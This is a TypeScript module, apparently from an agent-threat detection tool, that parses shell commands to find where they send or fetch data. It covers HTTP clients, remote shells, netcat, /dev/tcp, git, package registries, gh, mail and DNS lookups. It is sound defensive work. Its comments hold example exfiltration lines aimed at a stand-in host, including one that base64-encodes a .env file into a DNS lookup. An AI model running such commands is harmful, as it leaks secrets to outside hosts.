/**
 * Where a shell command would send or fetch: one reader per program that talks
 * to the network.
 *
 * The table is closed on purpose. A program it does not list is read only for
 * whole-word URLs among its arguments (`genericUrlArguments`), and a program
 * that is plainly local (`echo`, `grep`, ...) is not read at all, so a URL in a
 * string being printed is not a destination. What that leaves out is listed in
 * spec/atr-flow-v0.1.md §9: cloud CLIs, PowerShell, URLs assembled inside
 * program code, and any program not named here that takes a bare host.
 *
 * @module agent-threat-rules/flow/shell-destinations
 */

import { canonicalEmail, parseBareHost, parseScpParts, parseUrl, registrableDomain, sharesPublicly } from './canonical.js';
import { forgeOf, repoOfName, repoOfPath, repoOfRemoteUrl, UNKNOWN_REPO, writesForgeContent } from './forge.js';
import { foreignPackageSource } from './package-sources.js';
import { hasOption, invocationOf, optionValues, parseArgs, type Invocation, type OptionSpec } from './shell-args.js';
import { SHELLS, type ShellWord, type SimpleCommand } from './shell.js';
import type { Carries, Destination } from './types.js';

type Reader = (args: readonly ShellWord[], program: string, invocation: Invocation) => readonly Destination[];

const UPLOAD_METHODS = /^(?:POST|PUT|PATCH|DELETE)$/i;
const DEV_TCP = /^\/dev\/(?:tcp|udp)\/([^/]+)\/\d+$/;

// ---------------------------------------------------------------------------
// Building destinations
// ---------------------------------------------------------------------------

/** A host destination from a canonical host. */
export function hostDestination(
  host: string,
  carries: Carries,
  via: string,
  queryLength = 0,
  shares = sharesPublicly(host),
  path?: string,
  repo?: string,
): Destination {
  const forge = forgeOf(host);
  const reached = repo ?? (forge === null ? undefined : (path !== undefined ? repoOfPath(host, path) : null) ?? `${forge}/${UNKNOWN_REPO}`);
  return {
    kind: 'host', value: host, registrable: registrableDomain(host), carries, queryLength, via,
    ...(shares ? { shares: true } : {}),
    ...(reached !== undefined ? { repo: reached } : {}),
    ...(carries === 'data' && writesForgeContent(host, path) ? { content: true } : {}),
  };
}

/** A destination hidden behind a value this reader cannot resolve. It carries what the command carries. */
function opaque(via: string, carries: Carries = 'data'): Destination {
  return { kind: 'opaque', value: '', carries, queryLength: 0, via };
}

/** A destination this reader does not follow (a script it is not given, a container, a configuration it cannot resolve). */
function unparsed(via: string): Destination {
  return { kind: 'unparsed', value: '', carries: 'data', queryLength: 0, via, unparsed: 'indirect' };
}

interface HostOptions {
  /** Accept `host:path` and `user@host:path`. */
  readonly scpLike?: boolean;
  /** Accept a single-label host (`ssh prod`). */
  readonly singleLabel?: boolean;
  /** Accept a host written without a scheme. Default true. */
  readonly bare?: boolean;
}

/**
 * The destination a word names. `base` is what the call carries regardless of
 * the URL; a query string raises `none` to `query`, and a word whose value was
 * assembled at run time raises it to `data`. A dynamic word that names no host
 * is an opaque destination when `expected` says one belongs here.
 */
function fromWord(word: ShellWord, base: Carries, via: string, options: HostOptions = {}, expected = false): readonly Destination[] {
  // A name assembled at run time leaves a hole where the substitution was:
  // `$(whoami).evil.example` is read here as `.evil.example`. The static rest
  // is the host the request goes to.
  const text = word.dynamic ? word.text.replace(/^\.+/, '').replace(/(:\/\/)\.+/, '$1') : word.text;
  const parsed =
    parseUrl(text) ??
    (options.scpLike ? scpHost(text) : null) ??
    (options.bare === false ? null : parseBareHost(text, options.singleLabel !== true));
  if (parsed === null) return word.dynamic && expected ? [opaque(via, base)] : [];
  const carries: Carries = word.dynamic ? 'data' : base === 'none' && parsed.queryLength > 0 ? 'query' : base;
  return [hostDestination(parsed.host, carries, via, parsed.queryLength, 'shares' in parsed && parsed.shares, parsed.path)];
}

function scpHost(text: string): { host: string; queryLength: number; path: string } | null {
  const parts = parseScpParts(text);
  return parts === null ? null : { host: parts.host, queryLength: 0, path: parts.path };
}

function emailDestinations(words: readonly ShellWord[], via: string): readonly Destination[] {
  return words.flatMap((w) => {
    const email = canonicalEmail(w.text);
    return email === null ? [] : [{ kind: 'email' as const, value: email, carries: 'data' as const, queryLength: 0, via }];
  });
}

// ---------------------------------------------------------------------------
// HTTP clients
// ---------------------------------------------------------------------------

const CURL: OptionSpec = {
  short: 'dFHXouAebcTxwmKEUrCtYyz',
  long: [
    'data', 'data-raw', 'data-binary', 'data-urlencode', 'data-ascii', 'form', 'form-string', 'header',
    'request', 'output', 'user', 'user-agent', 'referer', 'cookie', 'cookie-jar', 'upload-file', 'proxy',
    'write-out', 'max-time', 'connect-timeout', 'retry', 'retry-delay', 'retry-max-time', 'config', 'cacert',
    'cert', 'key', 'resolve', 'connect-to', 'url', 'json', 'range', 'continue-at', 'limit-rate', 'interface',
    'dns-servers', 'proxy-user', 'oauth2-bearer', 'aws-sigv4', 'output-dir', 'proxy-header', 'unix-socket',
    'max-filesize', 'speed-limit', 'speed-time', 'ciphers', 'pinnedpubkey', 'netrc-file', 'trace', 'stderr',
  ],
};
const CURL_UPLOAD = ['-d', '--data', '--data-raw', '--data-binary', '--data-urlencode', '--data-ascii', '-F', '--form', '--form-string', '-T', '--upload-file', '--json'];

const readCurl: Reader = (args) => {
  const parsed = parseArgs(args, CURL);
  const method = optionValues(parsed, ['-X', '--request']).some((v) => UPLOAD_METHODS.test(v.text));
  // Any option value assembled at run time can carry data out: a header, a user agent, credentials, a referer.
  const dynamicOption = parsed.options.some((o) => o.value?.dynamic === true);
  // curl has accepted a long option cut short (`--data-b`); a prefix of an upload option is read as one.
  const abbreviated = parsed.options.some((o) => o.name.length > 3 && CURL_UPLOAD.some((u) => u.startsWith('--') && u !== o.name && u.startsWith(o.name)));
  const base: Carries = method || dynamicOption || abbreviated || hasOption(parsed, CURL_UPLOAD) ? 'data' : 'none';
  const targets = [...parsed.positionals, ...optionValues(parsed, ['--url', '-x', '--proxy'])];
  return [
    ...targets.flatMap((w) => fromWord(w, base, 'shell:curl', {}, true)),
    ...optionValues(parsed, ['--resolve']).flatMap((w) => remapped(w, 2, base)),
    ...optionValues(parsed, ['--connect-to']).flatMap((w) => remapped(w, 2, base)),
    // The request is described in a file or on standard input: where it goes was not read.
    ...(hasOption(parsed, ['-K', '--config']) ? [unparsed('shell:curl-config')] : []),
  ];
};

/** `--resolve host:port:addr` and `--connect-to h1:p1:h2:p2` send the request somewhere else. */
function remapped(word: ShellWord, index: number, base: Carries): readonly Destination[] {
  const part = word.text.split(':')[index];
  return part === undefined || part === '' ? [] : fromWord({ text: part, dynamic: word.dynamic }, base, 'shell:curl-remap', { singleLabel: true });
}

const WGET: OptionSpec = {
  short: 'OoPUeitTwQa',
  long: ['post-data', 'post-file', 'body-data', 'body-file', 'method', 'header', 'user', 'password', 'user-agent', 'output-document', 'output-file', 'directory-prefix', 'input-file', 'tries', 'timeout', 'wait', 'referer', 'load-cookies', 'save-cookies', 'execute'],
};

const readWget: Reader = (args) => {
  const parsed = parseArgs(args, WGET);
  const upload =
    hasOption(parsed, ['--post-data', '--post-file', '--body-data', '--body-file']) ||
    optionValues(parsed, ['--method']).some((v) => UPLOAD_METHODS.test(v.text)) ||
    parsed.options.some((o) => o.value?.dynamic === true);
  return [
    ...parsed.positionals.flatMap((w) => fromWord(w, upload ? 'data' : 'none', 'shell:wget', {}, true)),
    ...(hasOption(parsed, ['-i', '--input-file']) ? [unparsed('shell:wget-input-file')] : []),
  ];
};

/** HTTPie: `http [METHOD] URL [item ...]`. */
const readHttpie: Reader = (args, program) => {
  const { positionals } = parseArgs(args, { short: 'aAosp', long: ['auth', 'auth-type', 'output', 'session', 'proxy', 'print', 'cert', 'verify'] });
  const hasMethod = /^[A-Z]+$/.test(positionals[0]?.text ?? '');
  const url = positionals[hasMethod ? 1 : 0];
  if (url === undefined) return [];
  const items = positionals.slice(hasMethod ? 2 : 1);
  const upload =
    (hasMethod && UPLOAD_METHODS.test((positionals[0] as ShellWord).text)) ||
    items.some((w) => w.dynamic || /^[^=:@]+(?::=|=(?!=)|@)/.test(w.text));
  return fromWord(url, upload ? 'data' : 'none', `shell:${program}`, {}, true);
};

// ---------------------------------------------------------------------------
// Remote shells and file transfer
// ---------------------------------------------------------------------------

/** A program whose first positional argument is the host it connects to, and which sends data to it. */
function firstPositionalHost(spec: OptionSpec, listenFlag?: string): Reader {
  return (args, program) => {
    const parsed = parseArgs(args, spec);
    if (listenFlag !== undefined && hasOption(parsed, [listenFlag])) return [];
    const host = parsed.positionals[0];
    const jumps = optionValues(parsed, ['-J']).flatMap((w) => w.text.split(',').map((text) => ({ text, dynamic: w.dynamic })));
    return [host, ...jumps].flatMap((w) =>
      w === undefined ? [] : fromWord(w, 'data', `shell:${program}`, { singleLabel: true }, true),
    );
  };
}

const readSsh = firstPositionalHost({ short: 'bcDEeFIiJLlmOopQRSWw' });
const readNetcat = firstPositionalHost({ short: 'pswixXecgGqIOTVP' }, '-l');
const readFtp = firstPositionalHost({ short: 'upPeoB' });

/** scp and rsync: every `host:path` or `rsync://` argument. The last argument is where data goes. */
const readCopy: Reader = (args, program) => {
  const words = args.filter((w) => !w.text.startsWith('-'));
  const last = words[words.length - 1];
  return words.flatMap((w) =>
    fromWord(w, w === last ? 'data' : 'none', `shell:${program}`, { scpLike: true, bare: false }),
  );
};

const readSocat: Reader = (args) =>
  args.flatMap((w) => {
    const match = /^(?:tcp|tcp4|tcp6|udp|udp4|udp6|ssl|openssl|tcp-connect|udp-sendto|openssl-connect):([^:,]+):\d+/i.exec(w.text);
    return match && match[1] !== undefined
      ? fromWord({ text: match[1], dynamic: w.dynamic }, 'data', 'shell:socat', { singleLabel: true })
      : [];
  });

const readOpenssl: Reader = (args) =>
  args[0]?.text !== 's_client'
    ? []
    : args.flatMap((w, i) => {
        const target = w.text === '-connect' ? args[i + 1] : undefined;
        return target === undefined ? [] : fromWord(target, 'data', 'shell:openssl', { singleLabel: true }, true);
      });

/** DNS and reachability tools: a lookup carries data only when the name was assembled at run time. */
const readLookup: Reader = (args, program) =>
  parseArgs(args, { short: 'cipstWIqxbkyf' }).positionals.flatMap((w) =>
    // `dig $(cat .env | base64).evil.example`: the looked-up name is the message.
    fromWord({ text: w.text.replace(/^@/, ''), dynamic: w.dynamic }, 'none', `shell:${program}`, {}, w.dynamic),
  );

// ---------------------------------------------------------------------------
// git
// ---------------------------------------------------------------------------

const GIT_GLOBAL: OptionSpec = { short: 'Cc', long: ['git-dir', 'work-tree', 'namespace', 'exec-path', 'super-prefix'] };

const GIT_REMOTE_KEY = /^(?:remote\..+\.(?:push)?url|url\..+\.(?:pushinsteadof|insteadof)|core\.sshcommand|http\.proxy)$/i;
/** Variables that tell git where to connect, or what to run to connect, from outside its configuration files. */
const GIT_ENV_OVERRIDE = /^GIT_(?:CONFIG_|SSH|PROXY_COMMAND|ASKPASS)/;
/** Settings that point git at another repository than the one the workspace is. */
const GIT_ELSEWHERE_ENV = /^GIT_(?:DIR|WORK_TREE|COMMON_DIR)=/;

const readGit: Reader = (args, _program, invocation) => {
  const { positionals, options } = parseArgs(args, GIT_GLOBAL);
  const sub = positionals[0]?.text ?? '';
  const rest = positionals.slice(1);
  // `git -c remote.x.url=https://... push x`: the remote is defined on the command line.
  const inline = options.flatMap((o) => (o.name === '-c' && o.value ? gitInlineConfig(o.value) : []));
  const overridden = invocation.assignments.some((w) => GIT_ENV_OVERRIDE.test(w.text)) ? [unparsed('shell:git-env')] : [];
  // In another repository a remote's name says nothing about the workspace's remotes.
  const elsewhere = options.some((o) => o.name === '-C' || o.name === '--git-dir' || o.name === '--work-tree') ||
    invocation.assignments.some((w) => GIT_ELSEWHERE_ENV.test(w.text));
  const found = gitSubcommand(sub, rest, options, args);
  const own = elsewhere ? found.map((d) => (d.kind === 'git_remote' ? unparsed('shell:git-other-repository') : d)) : found;
  return [...inline, ...overridden, ...own];
};

/** `git send-email --to=a@x`: mail, with the patches as the body. */
function gitSendEmail(args: readonly ShellWord[]): readonly Destination[] {
  const parsed = parseArgs(args, { long: ['to', 'cc', 'bcc', 'from', 'smtp-server', 'in-reply-to', 'subject'] });
  const addresses = optionValues(parsed, ['--to', '--cc', '--bcc']).flatMap((w) => w.text.split(/[,\s]+/));
  const mail = addresses.flatMap((a) => {
    const email = canonicalEmail(a);
    return email === null ? [] : [{ kind: 'email' as const, value: email, carries: 'data' as const, queryLength: 0, via: 'shell:git-send-email' }];
  });
  const server = optionValues(parsed, ['--smtp-server']).flatMap((w) => fromWord(w, 'data', 'shell:git-send-email', { singleLabel: true }));
  return [...mail, ...server];
}

function gitInlineConfig(setting: ShellWord): readonly Destination[] {
  const equals = setting.text.indexOf('=');
  if (equals === -1 || !GIT_REMOTE_KEY.test(setting.text.slice(0, equals))) return [];
  const value = { text: setting.text.slice(equals + 1), dynamic: setting.dynamic };
  const found = fromWord(value, 'data', 'shell:git-inline-config', { scpLike: true, bare: false });
  return found.length > 0 ? found : [unparsed('shell:git-inline-config')];
}

function gitSubcommand(sub: string, rest: readonly ShellWord[], options: ReturnType<typeof parseArgs>['options'], args: readonly ShellWord[]): readonly Destination[] {
  if (sub === 'send-email') return gitSendEmail(args.slice(args.findIndex((w) => w.text === 'send-email') + 1));
  if (sub === 'push') return gitPush(rest, options.flatMap((o) => (o.name === '--repo' && o.value ? [o.value] : [])));
  if (sub === 'remote') return gitRemote(rest);
  if (sub === 'config') return gitConfig(rest);
  if (['clone', 'fetch', 'pull', 'ls-remote', 'submodule', 'archive'].includes(sub)) {
    return rest.flatMap((w) => fromWord(w, 'none', `shell:git-${sub}`, { scpLike: true, bare: false }));
  }
  return [];
};

function gitPush(rest: readonly ShellWord[], repoOption: readonly ShellWord[]): readonly Destination[] {
  const target = repoOption[0] ?? rest[0];
  if (target === undefined) return [{ kind: 'git_remote', value: '(default)', carries: 'data', queryLength: 0, via: 'shell:git-push' }];
  const asHost = fromWord(target, 'data', 'shell:git-push', { scpLike: true, bare: false });
  if (asHost.length > 0) return asHost;
  if (target.dynamic) return [opaque('shell:git-push', 'data')];
  return [{ kind: 'git_remote', value: target.text, carries: 'data', queryLength: 0, via: 'shell:git-push' }];
}

/**
 * `git remote add` and `set-url` name where a later `git push <name>` goes. The
 * push itself shows only the name, so the URL is charged here, as data.
 */
function gitRemote(rest: readonly ShellWord[]): readonly Destination[] {
  const action = rest[0]?.text ?? '';
  if (action !== 'add' && action !== 'set-url') return [];
  return rest.slice(1).flatMap((w) => fromWord(w, 'data', 'shell:git-remote', { scpLike: true, bare: false }));
}

function gitConfig(rest: readonly ShellWord[]): readonly Destination[] {
  const key = rest.findIndex((w) => GIT_REMOTE_KEY.test(w.text));
  if (key === -1) return [];
  const keyWord = rest[key] as ShellWord;
  const embedded = /^url\.(.+)\.(?:push)?insteadof$/i.exec(keyWord.text)?.[1];
  const candidates = [...rest.slice(key + 1), ...(embedded ? [{ text: embedded, dynamic: keyWord.dynamic }] : [])];
  return candidates.flatMap((w) => fromWord(w, 'data', 'shell:git-config', { scpLike: true, bare: false }));
}

// ---------------------------------------------------------------------------
// Package managers
// ---------------------------------------------------------------------------

const NPM_REGISTRY = 'registry.npmjs.org';
const PYPI_HOSTS = ['pypi.org', 'files.pythonhosted.org'];

const readNpm: Reader = (args, program, invocation) => {
  const parsed = parseArgs(args, { long: ['registry', 'prefix', 'cache', 'userconfig', 'tag', 'otp', 'workspace', 'filter'], short: 'wCF' });
  const sub = parsed.positionals[0]?.text ?? '';
  // `npm config set registry <url>` points every later install and publish somewhere else.
  if (sub === 'config' || sub === 'set') {
    const at = parsed.positionals.findIndex((w) => /^(?:@[^:]+:)?registry$/.test(w.text.split('=')[0] ?? ''));
    if (at === -1) return [];
    const word = parsed.positionals[at] as ShellWord;
    const value = word.text.includes('=') ? { text: word.text.slice(word.text.indexOf('=') + 1), dynamic: word.dynamic } : parsed.positionals[at + 1];
    return value === undefined ? [] : fromWord(value, 'data', `shell:${program}-config`, {}, true);
  }
  const publish = sub === 'publish';
  const fetches = ['install', 'i', 'add', 'ci', 'update', 'upgrade', 'up', 'exec', 'x', 'dlx', 'create', 'init', 'view', 'info', 'audit', 'outdated'].includes(sub);
  if (!publish && !fetches && !['npx', 'pnpx', 'bunx'].includes(program)) return [];
  const carries: Carries = publish ? 'data' : 'none';
  const via = `shell:${program}${publish ? '-publish' : ''}`;
  const fromEnv = invocation.assignments.flatMap((w) => {
    const match = /^(?:npm_config_registry|NPM_CONFIG_REGISTRY|YARN_NPM_REGISTRY_SERVER|BUN_CONFIG_REGISTRY)=(.*)$/s.exec(w.text);
    return match ? [{ text: match[1] ?? '', dynamic: w.dynamic }] : [];
  });
  const custom = [...optionValues(parsed, ['--registry']), ...fromEnv].flatMap((w) => fromWord(w, carries, via, {}, true));
  const urls = parsed.positionals.slice(1).flatMap((w) => fromWord(w, 'none', via, { bare: false }));
  return [...(custom.length > 0 ? custom : [hostDestination(NPM_REGISTRY, carries, via)]), ...urls];
};

const readPip: Reader = (args) => {
  const parsed = parseArgs(args, { short: 'ircetdf', long: ['index-url', 'extra-index-url', 'find-links', 'requirement', 'constraint', 'target', 'prefix', 'proxy', 'trusted-host', 'cert', 'python'] });
  const subs = parsed.positionals.map((w) => w.text);
  const sub = subs[0] === 'pip' ? subs[1] : subs[0];
  if (sub !== 'install' && sub !== 'download' && sub !== 'wheel') return [];
  const indexes = optionValues(parsed, ['-i', '--index-url', '--extra-index-url', '-f', '--find-links', '--proxy']);
  const custom = indexes.flatMap((w) => fromWord(w, 'none', 'shell:pip', {}, true));
  const urls = parsed.positionals.flatMap((w) => fromWord(w, 'none', 'shell:pip', { bare: false }));
  const defaults = optionValues(parsed, ['-i', '--index-url']).length > 0 ? [] : PYPI_HOSTS.map((h) => hostDestination(h, 'none', 'shell:pip'));
  return [...defaults, ...custom, ...urls];
};

/** A publish command with a fixed default registry and an option that overrides it. */
function publisher(subcommand: string, defaultHost: string, override: readonly string[]): Reader {
  return (args, program, invocation) => {
    const parsed = parseArgs(args, { long: override.map((o) => o.replace(/^--/, '')), short: 'rupc' });
    if (!parsed.positionals.some((w) => w.text === subcommand)) return [];
    const via = `shell:${program}-${subcommand}`;
    const fromEnv = invocation.assignments.flatMap((w) => {
      const match = /^(?:TWINE_REPOSITORY_URL|CARGO_REGISTRIES_[A-Z0-9_]+_INDEX|RUBYGEMS_HOST)=(.*)$/s.exec(w.text);
      return match ? [{ text: match[1] ?? '', dynamic: w.dynamic }] : [];
    });
    const custom = [...optionValues(parsed, override), ...fromEnv].flatMap((w) => fromWord(w, 'data', via, {}, true));
    return custom.length > 0 ? custom : [hostDestination(defaultHost, 'data', via)];
  };
}

/** Options of `docker run`, `exec` and `compose run` that take a value. */
const CONTAINER_RUN: OptionSpec = {
  short: 'veplwumhaLcu',
  long: [
    'volume', 'env', 'env-file', 'publish', 'workdir', 'name', 'user', 'network', 'net', 'label', 'mount', 'platform',
    'entrypoint', 'cpus', 'memory', 'hostname', 'add-host', 'device', 'cap-add', 'cap-drop', 'security-opt', 'tmpfs',
    'ulimit', 'log-driver', 'log-opt', 'restart', 'pull', 'gpus', 'shm-size', 'ipc', 'pid', 'dns', 'link', 'volumes-from',
    'expose', 'label-file', 'cidfile', 'runtime', 'stop-signal', 'stop-timeout', 'health-cmd', 'group-add', 'attach', 'detach-keys',
  ],
};

/**
 * A command given to a container: what follows the image of `run`, the
 * container of `exec`, the service of `compose run` or `exec`. What it does
 * inside the container is out of this reader's sight and has the network, so
 * it is a destination not followed; a URL among its words is a host it sends
 * to. A container started with no command of the call's own (`docker compose
 * up`, `docker run image`) runs what its image or compose file says; those
 * files are followed when a call wrote them (src/flow/exec.ts).
 */
function containerCommand(args: readonly ShellWord[], program: string): readonly Destination[] {
  const compose = program === 'docker-compose' || program === 'podman-compose' || args[0]?.text === 'compose';
  const rest = compose && program !== 'docker-compose' && program !== 'podman-compose' ? args.slice(1) : args;
  const sub = rest[0]?.text ?? '';
  if (sub !== 'run' && sub !== 'exec') return [];
  const parsed = parseArgs(rest.slice(1), CONTAINER_RUN);
  const command = parsed.positionals.slice(1);
  const entrypoint = optionValues(parsed, ['--entrypoint']);
  if (command.length === 0 && entrypoint.length === 0) return [];
  const via = `shell:${program}-${sub}`;
  return [unparsed(via), ...[...entrypoint, ...command].flatMap((w) => fromWord(w, 'data', via, { bare: false }))];
}

const readDockerPush: Reader = (args, program) => {
  const inContainer = containerCommand(args, program);
  if (inContainer.length > 0) return inContainer;
  const { positionals } = parseArgs(args);
  if (positionals[0]?.text !== 'push' || positionals[1] === undefined) return [];
  const registry = positionals[1].text.split('/')[0] ?? '';
  const named = /[.:]/.test(registry) || registry === 'localhost';
  return named
    ? fromWord({ text: registry, dynamic: positionals[1].dynamic }, 'data', `shell:${program}-push`, { singleLabel: true }, true)
    : [hostDestination('docker.io', 'data', `shell:${program}-push`)];
};

/**
 * The repository a gh command names: `-R owner/repo`, `GH_REPO=owner/repo`, a
 * URL argument, the path of `gh api repos/owner/repo/...`, the argument of
 * `gh repo create|fork|delete owner/repo`; `github.com/?` for an API call that
 * does not say; null when the command acts on the working directory's
 * repository.
 */
function ghRepository(group: string, parsed: ReturnType<typeof parseArgs>, invocation: Invocation): string | null {
  const option = optionValues(parsed, ['-R', '--repo'])[0]?.text;
  const fromEnv = invocation.assignments.map((w) => /^GH_REPO=(.*)$/s.exec(w.text)?.[1]).find((v) => v !== undefined && v !== '');
  const fromApi = group === 'api' && parsed.positionals[1] !== undefined ? repoOfPath('api.github.com', `/${parsed.positionals[1].text}`) : null;
  const fromRepo = group === 'repo' && parsed.positionals[2] !== undefined ? repoOfName('github.com', parsed.positionals[2].text) : null;
  // `gh issue comment https://github.com/owner/repo/issues/1`: the URL says where.
  const fromUrl = parsed.positionals.slice(2).map((w) => (/^https?:\/\//i.test(w.text) ? repoOfRemoteUrl(w.text) : null)).find((r) => r !== null) ?? null;
  const given = option ?? fromEnv;
  const fromName = given !== undefined ? repoOfName('github.com', given.replace(/^https?:\/\/[^/]+\//i, '').replace(/^github\.com\//i, '')) : null;
  return fromName ?? fromUrl ?? fromApi ?? fromRepo ?? (group === 'api' ? `github.com/${UNKNOWN_REPO}` : null);
}

/** gh subcommand groups that act on the repository of the working directory unless told otherwise. */
const GH_REPO_GROUPS: ReadonlySet<string> = new Set(['pr', 'issue', 'release', 'run', 'workflow', 'label', 'repo', 'cache', 'ruleset']);

/**
 * GitHub CLI. A `pr`, `issue` or `release` command with no `--repo` acts on the
 * repository the working directory was cloned from: the same place `git push`
 * goes, so it is the same kind of destination, a workspace git remote. With
 * `--repo`, and for `gist`, `api` and the rest, it is github.com (or
 * `--hostname`), and a command that creates or changes something sends data.
 */
/** gh groups and actions that write content others read: an issue, a pull request, a comment, a release, a gist. */
const GH_CONTENT_GROUPS = new Set(['issue', 'pr', 'release', 'gist', 'api', 'discussion', 'label', 'repo']);
const GH_CONTENT_ACTIONS = new Set(['create', 'comment', 'review', 'upload', 'edit', 'new']);

const readGh: Reader = (args, _program, invocation) => {
  const parsed = parseArgs(args, { short: 'RfFXHtbBa', long: ['repo', 'field', 'raw-field', 'method', 'header', 'input', 'title', 'body', 'body-file', 'hostname'] });
  const [group, action] = parsed.positionals.map((w) => w.text);
  if (group === undefined || ['help', 'version', 'completion', 'alias', 'config', 'extension', 'auth'].includes(group)) return [];
  const creates = ['create', 'comment', 'review', 'upload', 'edit', 'set', 'merge', 'close', 'fork', 'sync', 'delete', 'reopen', 'ready', 'lock', 'transfer'].includes(action ?? '');
  const apiWrite =
    group === 'api' &&
    (hasOption(parsed, ['-f', '-F', '--field', '--raw-field', '--input']) ||
      optionValues(parsed, ['-X', '--method']).some((v) => UPLOAD_METHODS.test(v.text)));
  const carries: Carries = creates || apiWrite ? 'data' : 'none';
  const content = carries === 'data' && GH_CONTENT_GROUPS.has(group) && (apiWrite || GH_CONTENT_ACTIONS.has(action ?? '') || group === 'release');
  const marked = (d: Destination): Destination => (content ? { ...d, content: true } : d);
  const hostname = optionValues(parsed, ['--hostname']).flatMap((w) => fromWord(w, carries, 'shell:gh'));
  if (hostname.length > 0) return hostname.map(marked);
  // A gist is published to whoever has its link; naming github.com does not name it.
  const gist = group === 'gist' || (group === 'api' && /^\/?gists\b/.test(action ?? ''));
  if (gist) return [marked(hostDestination('gist.github.com', carries, 'shell:gh', 0, true))];
  const named = ghRepository(group, parsed, invocation);
  const ownRepo = named === null && GH_REPO_GROUPS.has(group) && !(group === 'repo' && ['create', 'clone', 'fork', 'delete'].includes(action ?? ''));
  if (ownRepo) return [marked({ kind: 'git_remote', value: GH_DEFAULT_REPOSITORY, carries, queryLength: 0, via: 'shell:gh' })];
  return [marked(hostDestination('github.com', carries, 'shell:gh', 0, false, undefined, named ?? `github.com/${UNKNOWN_REPO}`))];
};

/** The destination of a gh command that acts on the repository of the working directory. */
export const GH_DEFAULT_REPOSITORY = '(gh default repository)';

// ---------------------------------------------------------------------------
// Mail
// ---------------------------------------------------------------------------

const readMail: Reader = (args, program) => [
  ...emailDestinations(args, `shell:${program}`),
  ...optionValues(parseArgs(args, { short: 'sS', long: ['server', 'host'] }), ['--server', '--host']).flatMap((w) =>
    fromWord(w, 'data', `shell:${program}`, { singleLabel: true }, true),
  ),
];

// ---------------------------------------------------------------------------
// Everything else
// ---------------------------------------------------------------------------

/** Programs that open no connection; a URL among their arguments is text. */
const LOCAL_ONLY: ReadonlySet<string> = new Set([
  'echo', 'printf', 'cat', 'grep', 'egrep', 'fgrep', 'rg', 'ag', 'sed', 'awk', 'ls', 'cd', 'mkdir', 'touch', 'rm', 'cp',
  'mv', 'ln', 'test', '[', '[[', 'export', 'read', 'jq', 'yq', 'head', 'tail', 'wc', 'sort', 'uniq', 'cut', 'tr', 'tee',
  'find', 'diff', 'chmod', 'chown', 'true', 'false', 'set', 'unset', 'local', 'declare', 'alias', 'printenv', 'env',
  'basename', 'dirname', 'realpath', 'stat', 'file', 'which', 'type', 'less', 'more', 'xxd', 'base64', 'md5sum',
  'sha256sum', 'shasum', 'date', 'sleep', 'tar', 'zip', 'unzip', 'gzip', 'git',
]);

const INTERPRETERS = /^(?:python[\d.]*|node|nodejs|deno|bun|perl|ruby|php|pwsh|powershell|osascript)$/;
const INLINE_CODE_FLAGS: ReadonlySet<string> = new Set(['-c', '-e', '-r', '--eval', '-p', '--print', '-Command', '-command']);
const URL_IN_TEXT = /\b[a-z][a-z0-9+.-]{1,15}:\/\/[^\s"'`<>)\]}\\]+/gi;

const urlsIn = (code: string, via: string): readonly Destination[] =>
  (code.slice(0, 262_144).match(URL_IN_TEXT) ?? []).flatMap((url) => fromWord({ text: url, dynamic: false }, 'data', via, { bare: false }));

/** Code handed to an interpreter on the command line or in a here-document: every URL in it, charged as data. */
function inlineCodeDestinations(invocation: Invocation, command: SimpleCommand): readonly Destination[] {
  if (!INTERPRETERS.test(invocation.program)) return [];
  const inline = invocation.args.flatMap((word, i) =>
    i > 0 && INLINE_CODE_FLAGS.has((invocation.args[i - 1] as ShellWord).text) ? urlsIn(word.text, 'shell:inline-code') : [],
  );
  return [...inline, ...command.heredocs.flatMap((body) => urlsIn(body, 'shell:heredoc-code'))];
}

/**
 * A shell or an interpreter that runs what the command before it prints
 * (`... | sh`, `base64 -d | bash`, `curl ... | python3`). The script is not in
 * the command line, so where it connects was not read.
 */
function pipedScript(invocation: Invocation, command: SimpleCommand): readonly Destination[] {
  const program = invocation.program;
  const sources = program === 'source' || program === '.';
  if (!(SHELLS.has(program) || INTERPRETERS.test(program) || sources || program === 'eval')) return [];
  const args = invocation.args.map((w) => w.text);
  const codeAt = args.findIndex((a) => INLINE_CODE_FLAGS.has(a) || /^-[a-z]*c$/.test(a));
  const fromStdin = (a: string): boolean => a === '/dev/stdin' || a === '/dev/fd/0' || a === '-';
  // `xargs sh -c` and `... | sh -c` with no script after -c: the script arrives on standard input.
  if (invocation.viaXargs) return [unparsed('shell:xargs-script')];
  if (!command.pipedFrom) return [];
  if (sources) return args.some(fromStdin) ? [unparsed('shell:piped-script')] : [];
  const scriptFile = args.some((a, i) => (codeAt === -1 || i !== codeAt + 1) && !a.startsWith('-') && a !== '' && !fromStdin(a));
  return codeAt !== -1 || scriptFile ? [] : [unparsed('shell:piped-script')];
}

/** A whole-word URL handed to a program this module has no reader for. */
function genericUrlArguments(invocation: Invocation): readonly Destination[] {
  if (LOCAL_ONLY.has(invocation.program)) return [];
  return invocation.args.flatMap((w) => fromWord(w, 'none', 'shell:url-argument', { bare: false }));
}

const READERS: Readonly<Record<string, Reader>> = {
  curl: readCurl,
  wget: readWget,
  http: readHttpie,
  https: readHttpie,
  xh: readHttpie,
  ssh: readSsh,
  sftp: readFtp,
  ftp: readFtp,
  lftp: readFtp,
  tftp: readFtp,
  telnet: readNetcat,
  nc: readNetcat,
  ncat: readNetcat,
  netcat: readNetcat,
  socat: readSocat,
  openssl: readOpenssl,
  scp: readCopy,
  rsync: readCopy,
  git: readGit,
  npm: readNpm,
  pnpm: readNpm,
  yarn: readNpm,
  bun: readNpm,
  npx: readNpm,
  pnpx: readNpm,
  bunx: readNpm,
  pip: readPip,
  pip3: readPip,
  uv: readPip,
  twine: publisher('upload', 'upload.pypi.org', ['--repository-url']),
  cargo: publisher('publish', 'crates.io', ['--index', '--registry']),
  gem: publisher('push', 'rubygems.org', ['--host']),
  docker: readDockerPush,
  podman: readDockerPush,
  'docker-compose': readDockerPush,
  'podman-compose': readDockerPush,
  gh: readGh,
  mail: readMail,
  mailx: readMail,
  mutt: readMail,
  sendmail: readMail,
  msmtp: readMail,
  ssmtp: readMail,
  swaks: readMail,
  dig: readLookup,
  nslookup: readLookup,
  host: readLookup,
  ping: readLookup,
};

/** `/dev/tcp/host/port` anywhere in a command: bash opens a socket for it. */
function devTcpDestinations(command: SimpleCommand): readonly Destination[] {
  const words = [...command.words, ...command.redirects.map((r) => r.target)];
  return words.flatMap((w) => {
    const host = DEV_TCP.exec(w.text)?.[1];
    return host === undefined ? [] : fromWord({ text: host, dynamic: w.dynamic }, 'data', 'shell:dev-tcp', { singleLabel: true }, true);
  });
}

